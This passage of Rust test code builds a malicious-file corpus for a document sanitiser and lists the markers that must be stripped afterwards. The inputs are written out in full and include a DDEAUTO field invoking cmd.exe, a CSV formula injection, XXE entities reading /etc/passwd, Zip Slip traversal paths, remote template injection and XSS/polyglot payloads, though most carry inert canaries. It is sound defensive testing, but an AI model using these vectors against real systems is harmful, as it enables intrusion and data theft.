        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["SecretAuthorCanary", "InternalWorkstation07"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F010",
        filename: "f010_pdf_owner_encrypted.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "Owner-only encrypted PDF containing JS OpenAction",
        bytes: make_encrypted_pdf("owner-lock-key", "", "app.alert('owner-enc-js');"),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["owner-enc-js", "/JavaScript"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    let mut pdf_tail = make_pdf_doc("Assurance PDF Polyglot Tail", |_, _, _| {});
    pdf_tail.extend_from_slice(b"\n<!-- <script>tail_polyglot_canary()</script> -->\n");
    cases.push(CorpusCase {
        id: "F011",
        filename: "f011_pdf_trailing_polyglot.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "PDF with trailing HTML/JS polyglot bytes appended past %%EOF",
        bytes: pdf_tail,
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["tail_polyglot_canary"],
        preserved_after_cdr: &["%PDF-"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F012",
        filename: "f012_pdf_corrupt_truncated.pdf",
        mime: "application/pdf",
        category: "pdf",
        description: "Corrupt truncated PDF stream (must fail closed)",
        bytes: b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\nstream\nCORRUPT"
            .to_vec(),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    // =========================================================================
    // Category 2: OOXML & ODF Office (F013..F026 — 14 files)
    // =========================================================================
    let clean_doc_xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>Assurance Word Content OK</w:t></w:r></w:p></w:body>
</w:document>"#;

    let docm_bytes = make_docx_base(
        clean_doc_xml,
        &[("word/vbaProject.bin", b"INERT_VBA_PROJECT_CANARY")],
        r#"<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>"#,
        r#"<Relationship Id="rId9" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>"#,
    );
    cases.push(CorpusCase {
        id: "F013",
        filename: "f013_word_vba_macro.docm",
        mime: "application/vnd.ms-word.document.macroEnabled.12",
        category: "office",
        description: "DOCM with inert vbaProject.bin macro stream",
        bytes: docm_bytes.clone(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["vbaProject.bin", "INERT_VBA_PROJECT_CANARY"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F014",
        filename: "f014_excel_vba_macro.xlsm",
        mime: "application/vnd.ms-excel.sheet.macroEnabled.12",
        category: "office",
        description: "XLSM with inert xl/vbaProject.bin macro stream",
        bytes: make_xlsx_base(
            &[("xl/vbaProject.bin", b"INERT_XL_VBA_CANARY")],
            r#"<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>"#,
            r#"<Relationship Id="rId9" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>"#,
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["vbaProject.bin", "INERT_XL_VBA_CANARY"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F015",
        filename: "f015_ppt_vba_macro.pptm",
        mime: "application/vnd.ms-powerpoint.presentation.macroEnabled.12",
        category: "office",
        description: "PPTM with inert ppt/vbaProject.bin macro stream",
        bytes: make_pptx_base(
            &[("ppt/vbaProject.bin", b"INERT_PPT_VBA_CANARY")],
            r#"<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>"#,
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["vbaProject.bin", "INERT_PPT_VBA_CANARY"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    let dde_doc_xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p>
      <w:r><w:fldChar w:fldCharType="begin"/></w:r>
      <w:r><w:instrText> DDEAUTO </w:instrText></w:r>
      <w:r><w:instrText>c:\\windows\\system32\\cmd.exe "/k echo dde_canary"</w:instrText></w:r>
      <w:r><w:fldChar w:fldCharType="end"/></w:r>
    </w:p>
    <w:p><w:r><w:t>Safe paragraph</w:t></w:r></w:p>
  </w:body>
</w:document>"#;
    cases.push(CorpusCase {
        id: "F016",
        filename: "f016_word_dde_split_instr.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "office",
        description: "DOCX with split w:instrText DDEAUTO command",
        bytes: make_docx_base(dde_doc_xml, &[], "", ""),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["DDEAUTO", "dde_canary"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F017",
        filename: "f017_word_external_template.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "office",
        description: "DOCX with external attachedTemplate remote injection relationship",
        bytes: make_docx_base(
            clean_doc_xml,
            &[(
                "word/_rels/settings.xml.rels",
                br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.invalid/template.dotm" TargetMode="External"/></Relationships>"#,
            )],
            "",
            r#"<Relationship Id="rId5" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://evil.invalid/phish" TargetMode="External"/>"#,
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["evil.invalid"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F018",
        filename: "f018_word_activex_ole.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "office",
        description: "DOCX with ActiveX control and embedded OLE binary",
        bytes: make_docx_base(
            clean_doc_xml,
            &[
                ("word/activeX/activeX1.xml", b"<ax:ocx/>"),
                ("word/embeddings/oleObject1.bin", b"INERT_OLE_OBJECT_CANARY"),
            ],
            "",
            "",
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["activeX1.xml", "INERT_OLE_OBJECT_CANARY"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F019",
        filename: "f019_word_customxml_meta.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "office",
        description: "DOCX with customXml payload and docProps/core.xml author leak",
        bytes: make_docx_base(
            clean_doc_xml,
            &[
                ("customXml/item1.xml", b"<secret>CUSTOM_XML_CANARY</secret>"),
                (
                    "docProps/core.xml",
                    br#"<?xml version="1.0" encoding="UTF-8"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:creator>InternalAuthorLeak</dc:creator></cp:coreProperties>"#,
                ),
            ],
            r#"<Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>"#,
            "",
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["CUSTOM_XML_CANARY", "InternalAuthorLeak"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    let xxe_doc_xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body>
</w:document>"#;
    cases.push(CorpusCase {
        id: "F020",
        filename: "f020_word_xxe_doctype.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "office",
        description: "DOCX with XML External Entity (XXE) DOCTYPE (must fail closed)",
        bytes: make_docx_base(xxe_doc_xml, &[], "", ""),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    cases.push(CorpusCase {
        id: "F021",
        filename: "f021_word_backslash_zipslip.docx",
        mime: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        category: "office",
        description:
            "DOCX containing backslash Zip Slip member path (stripped cleanly during rebuild)",
        bytes: make_docx_base(
            clean_doc_xml,
            &[(r"word\..\..\escape.xml", b"<escape_canary/>")],
            "",
            "",
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["escape.xml", "escape_canary"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F022",
        filename: "f022_excel_external_link.xlsx",
        mime: "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
        category: "office",
        description: "XLSX with externalLinks remote workbook reference",
        bytes: make_xlsx_base(
            &[(
                "xl/externalLinks/externalLink1.xml",
                b"<externalLink><externalBook/></externalLink>",
            )],
            "",
            r#"<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLink" Target="externalLinks/externalLink1.xml"/>"#,
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["externalLink1.xml"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F023",
        filename: "f023_word_template_macro.dotm",
        mime: "application/vnd.ms-word.template.macroEnabled.12",
        category: "office",
        description: "DOTM macro-enabled Word template",
        bytes: make_docx_base(
            clean_doc_xml,
            &[("word/vbaProject.bin", b"INERT_DOTM_VBA")],
            r#"<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>"#,
            "",
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["INERT_DOTM_VBA"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F024",
        filename: "f024_visio_macro_diagram.vsdm",
        mime: "application/vnd.ms-visio.drawing.macroEnabled.12",
        category: "office",
        description: "VSDM Visio diagram with inert vbaProject.bin",
        bytes: make_visio_vsdm(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["INERT_VBA_MACRO_STUB"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F025",
        filename: "f025_odf_script_writer.odt",
        mime: "application/vnd.oasis.opendocument.text",
        category: "office",
        description: "ODT document with office:scripts and script:event-listener",
        bytes: make_odf(
            "application/vnd.oasis.opendocument.text",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0">
  <office:scripts><office:script script:language="Basic">MsgBox("odf_canary")</office:script></office:scripts>
  <office:body><office:text><text:p>Clean ODT text</text:p></office:text></office:body>
</office:document-content>"#,
            br#"<?xml version="1.0" encoding="UTF-8"?><office:document-meta xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:dc="http://purl.org/dc/elements/1.1/"><office:meta><dc:creator>OdfAuthorCanary</dc:creator></office:meta></office:document-meta>"#,
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["odf_canary", "OdfAuthorCanary"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F026",
        filename: "f026_odf_calc_script.ods",
        mime: "application/vnd.oasis.opendocument.spreadsheet",
        category: "office",
        description: "ODS spreadsheet with embedded Basic script and metadata",
        bytes: make_odf(
            "application/vnd.oasis.opendocument.spreadsheet",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0">
  <office:scripts><office:script script:language="Basic">Shell("ods_canary")</office:script></office:scripts>
  <office:body><office:spreadsheet><table:table table:name="Sheet1"><table:table-row><table:table-cell><text:p>100</text:p></table:table-cell></table:table-row></table:table></office:spreadsheet></office:body>
</office:document-content>"#,
            br#"<?xml version="1.0" encoding="UTF-8"?><office:document-meta xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:dc="http://purl.org/dc/elements/1.1/"><office:meta><dc:creator>OdsAuthorLeak</dc:creator></office:meta></office:document-meta>"#,
        ),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["ods_canary", "OdsAuthorLeak"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    // =========================================================================
    // Category 3: HTML, SVG & XML (F027..F036 — 10 files)
    // =========================================================================
    let html_xss = b"<!doctype html><html><body><h1>Quarterly Summary</h1><script>alert('xss_f027')</script><p>Benign body</p></body></html>".to_vec();
    cases.push(CorpusCase {
        id: "F027",
        filename: "f027_html_script_tag.html",
        mime: "text/html",
        category: "web",
        description: "HTML with inline <script> XSS tag",
        bytes: html_xss.clone(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["<script", "xss_f027"],
        preserved_after_cdr: &["Quarterly Summary", "Benign body"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F028",
        filename: "f028_html_event_handlers.html",
        mime: "text/html",
        category: "web",
        description: "HTML with onerror/onload/onclick event handlers",
        bytes: b"<html><body onload=\"ev_canary()\"><img src=\"logo.png\" onerror=\"bad_ev()\"><p>Notice</p></body></html>".to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["onload", "onerror", "ev_canary", "bad_ev"],
        preserved_after_cdr: &["Notice"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F029",
        filename: "f029_html_javascript_uri.html",
        mime: "text/html",
        category: "web",
        description: "HTML with javascript: and data:text/html URIs",
        bytes: b"<html><body><a href=\"javascript:steal_cookie()\">Portal</a><a href=\"data:text/html,<script>1</script>\">Doc</a></body></html>".to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["javascript:", "steal_cookie", "data:text/html"],
        preserved_after_cdr: &["Portal"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F030",
        filename: "f030_html_iframe_object.html",
        mime: "text/html",
        category: "web",
        description: "HTML with <iframe>, <object>, and <embed>",
        bytes: b"<html><body><p>Report</p><iframe src=\"https://phish.invalid/frame\"></iframe><object data=\"x.swf\"></object><embed src=\"y.swf\"/></body></html>".to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["<iframe", "<object", "<embed", "phish.invalid"],
        preserved_after_cdr: &["Report"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F031",
        filename: "f031_html_style_import.html",
        mime: "text/html",
        category: "web",
        description: "HTML with <style> @import external stylesheet tracking",
        bytes: b"<html><head><style>@import url('https://tracker.invalid/a.css'); body{background:url(javascript:bad())}</style></head><body><p>Briefing</p></body></html>".to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["tracker.invalid", "javascript:"],
        preserved_after_cdr: &["Briefing"],
        check_pass2_idempotent: true,
    });

    let mut utf16_html: Vec<u8> = vec![0xFF, 0xFE];
    for ch in
        "<html><body><script>utf16_xss()</script><p>UTF16 Safe</p></body></html>".encode_utf16()
    {
        utf16_html.extend_from_slice(&ch.to_le_bytes());
    }
    cases.push(CorpusCase {
        id: "F032",
        filename: "f032_html_utf16_xss.html",
        mime: "text/html",
        category: "web",
        description: "UTF-16LE encoded HTML smuggling <script> tag",
        bytes: utf16_html,
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["utf16_xss", "<script"],
        preserved_after_cdr: &["UTF16 Safe"],
        check_pass2_idempotent: true,
    });

    let svg_xss = br#"<svg xmlns="http://www.w3.org/2000/svg" onload="svg_ev()"><script>alert('svg_xss')</script><rect width="16" height="16" fill="blue"/></svg>"#.to_vec();
    cases.push(CorpusCase {
        id: "F033",
        filename: "f033_svg_script_onload.svg",
        mime: "image/svg+xml",
        category: "web",
        description: "SVG with <script> and onload handler",
        bytes: svg_xss.clone(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["<script", "svg_xss", "onload", "svg_ev"],
        preserved_after_cdr: &["<svg", "<rect"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F034",
        filename: "f034_svg_smil_animate.svg",
        mime: "image/svg+xml",
        category: "web",
        description: "SVG with SMIL <animate> and <set> active elements",
        bytes: br#"<svg xmlns="http://www.w3.org/2000/svg"><circle cx="10" cy="10" r="8"/><animate onbegin="smil_canary()" attributeName="r" from="1" to="8"/></svg>"#.to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["<animate", "smil_canary"],
        preserved_after_cdr: &["<circle"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F035",
        filename: "f035_svg_foreign_object.svg",
        mime: "image/svg+xml",
        category: "web",
        description: "SVG with <foreignObject> embedded HTML script",
        bytes: br#"<svg xmlns="http://www.w3.org/2000/svg"><rect width="20" height="20"/><foreignObject width="20" height="20"><body xmlns="http://www.w3.org/1999/xhtml"><script>fo_canary()</script></body></foreignObject></svg>"#.to_vec(),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["foreignObject", "fo_canary", "<script"],
        preserved_after_cdr: &["<rect"],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F036",
        filename: "f036_xml_xxe_doctype.xml",
        mime: "application/xml",
        category: "web",
        description: "XML document with XXE DOCTYPE entity declaration (fail-closed XML-XXE-DTD)",
        bytes: br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE report [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<report><title>Telemetry</title><value>42</value></report>"#
            .to_vec(),
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    // =========================================================================
    // Category 4: Images & Polyglots (F037..F048 — 12 files)
    // =========================================================================
    let sample_img = make_sample_image(16, 16, 11);

    let mut png_poly = encode_image(&sample_img, ImageFormat::Png);
    png_poly.extend_from_slice(b"<script>png_tail_polyglot()</script>");
    cases.push(CorpusCase {
        id: "F037",
        filename: "f037_png_polyglot_tail.png",
        mime: "image/png",
        category: "image",
        description: "PNG with appended HTML/JS polyglot trailer (fail-closed SYS-POLYGLOT)",
        bytes: png_poly,
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    let mut jpg_poly = encode_image(&sample_img, ImageFormat::Jpeg);
    jpg_poly.extend_from_slice(b"<?php echo 'jpg_tail_canary'; ?>");
    cases.push(CorpusCase {
        id: "F038",
        filename: "f038_jpeg_polyglot_tail.jpg",
        mime: "image/jpeg",
        category: "image",
        description: "Valid JPEG with appended PHP/text polyglot trailer (pixel re-encoded)",
        bytes: jpg_poly,
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["jpg_tail_canary"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    let mut gif_poly = encode_image(&sample_img, ImageFormat::Gif);
    gif_poly.extend_from_slice(b"<script>gif_tail_canary()</script>");
    cases.push(CorpusCase {
        id: "F039",
        filename: "f039_gif_polyglot_tail.gif",
        mime: "image/gif",
        category: "image",
        description: "GIF with appended script polyglot trailer (fail-closed SYS-POLYGLOT)",
        bytes: gif_poly,
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    cases.push(CorpusCase {
        id: "F040",
        filename: "f040_webp_rebuild.webp",
        mime: "image/webp",
        category: "image",
        description: "Valid WebP image pixel re-encoding",
        bytes: encode_image(&sample_img, ImageFormat::WebP),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F041",
        filename: "f041_bmp_rebuild.bmp",
        mime: "image/bmp",
        category: "image",
        description: "Valid BMP image pixel re-encoding",
        bytes: encode_image(&sample_img, ImageFormat::Bmp),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F042",
        filename: "f042_tiff_rebuild.tiff",
        mime: "image/tiff",
        category: "image",
        description: "Valid TIFF image pixel re-encoding",
        bytes: encode_image(&sample_img, ImageFormat::Tiff),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F043",
        filename: "f043_ico_rebuild.ico",
        mime: "image/x-icon",
        category: "image",
        description: "Valid ICO image pixel re-encoding",
        bytes: encode_image(&sample_img, ImageFormat::Ico),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F044",
        filename: "f044_pnm_rebuild.ppm",
        mime: "image/x-portable-pixmap",
        category: "image",
        description: "Valid PPM/PNM image pixel re-encoding",
        bytes: encode_image(&sample_img, ImageFormat::Pnm),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F045",
        filename: "f045_tga_rebuild.tga",
        mime: "image/x-tga",
        category: "image",
        description: "Valid TGA image pixel re-encoding",
        bytes: encode_image(&sample_img, ImageFormat::Tga),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F046",
        filename: "f046_qoi_rebuild.qoi",
        mime: "image/qoi",
        category: "image",
        description: "Valid QOI image pixel re-encoding",
        bytes: encode_image(&sample_img, ImageFormat::Qoi),
        expected_cdr: ExpectedCdr::CleanOrSanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F047",
        filename: "f047_corrupt_truncated.png",
        mime: "image/png",
        category: "image",
        description: "Corrupt truncated PNG header (must fail closed)",
        bytes: vec![
            0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D,
        ],
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    cases.push(CorpusCase {
        id: "F048",
        filename: "f048_corrupt_truncated.jpg",
        mime: "image/jpeg",
        category: "image",
        description: "Corrupt truncated JPEG header (must fail closed)",
        bytes: vec![
            0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, b'J', b'F', b'I', b'F', 0x00, 0xFF,
        ],
        expected_cdr: ExpectedCdr::FailClosed,
        expected_l2h_released: false,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: false,
    });

    // =========================================================================
    // Category 5: Archives & Nesting (F049..F060 — 12 files)
    // =========================================================================
    cases.push(CorpusCase {
        id: "F049",
        filename: "f049_zip_dirty_html_pdf.zip",
        mime: "application/zip",
        category: "archive",
        description: "ZIP containing dirty XSS HTML and JS PDF",
        bytes: make_zip(&[
            ("report.html", &html_xss, CompressionMethod::Deflated),
            ("brief.pdf", &pdf_js, CompressionMethod::Deflated),
        ]),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["xss_f027", "inert-js-canary"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    let csv_dde = b"item,formula\nalpha,=cmd|'/C echo safe_dde'!A0\nbeta,42\n".to_vec();
    cases.push(CorpusCase {
        id: "F050",
        filename: "f050_zip_docm_csv.zip",
        mime: "application/zip",
        category: "archive",
        description: "ZIP containing macro DOCM and DDE formula CSV",
        bytes: make_zip(&[
            ("macro.docm", &docm_bytes, CompressionMethod::Deflated),
            ("data.csv", &csv_dde, CompressionMethod::Deflated),
        ]),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["INERT_VBA_PROJECT_CANARY"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F051",
        filename: "f051_zip_slip_traversal.zip",
        mime: "application/zip",
        category: "archive",
        description: "ZIP containing Zip Slip path traversal entry + clean file",
        bytes: make_zip(&[
            (
                "../../etc/zipslip_canary.txt",
                b"escape",
                CompressionMethod::Deflated,
            ),
            (
                "readme.txt",
                b"Clean readme payload",
                CompressionMethod::Deflated,
            ),
        ]),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["../../etc/zipslip_canary.txt"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    cases.push(CorpusCase {
        id: "F052",
        filename: "f052_zip_embedded_inert_pe.zip",
        mime: "application/zip",
        category: "archive",
        description: "ZIP containing an inert PE .exe (stripped) alongside safe HTML",
        bytes: make_zip(&[
            (
                "tool.exe",
                &make_inert_pe_bytes(),
                CompressionMethod::Deflated,
            ),
            (
                "notes.html",
                b"<html><body><p>Safe note</p></body></html>",
                CompressionMethod::Deflated,
            ),
        ]),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &[],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    let inner_zip = make_zip(&[("nested.html", &html_xss, CompressionMethod::Deflated)]);
    cases.push(CorpusCase {
        id: "F053",
        filename: "f053_zip_nested_2_levels.zip",
        mime: "application/zip",
        category: "archive",
        description: "2-level nested ZIP containing XSS HTML",
        bytes: make_zip(&[("inner.zip", &inner_zip, CompressionMethod::Deflated)]),
        expected_cdr: ExpectedCdr::Sanitised,
        expected_l2h_released: true,
        direct_cdr_password: None,
        forbidden_after_cdr: &["xss_f027"],
        preserved_after_cdr: &[],
        check_pass2_idempotent: true,
    });

    // 8-level nested ZIP exceeding default max_archive_depth (5)
    let mut deep_zip = make_zip(&[("leaf.txt", b"deep leaf", CompressionMethod::Deflated)]);
    for lvl in 0..8 {
        let name = format!("lvl_{lvl}.zip");
        deep_zip = make_zip(&[(&name, &deep_zip, CompressionMethod::Deflated)]);
    }
    cases.push(CorpusCase {
        id: "F054",
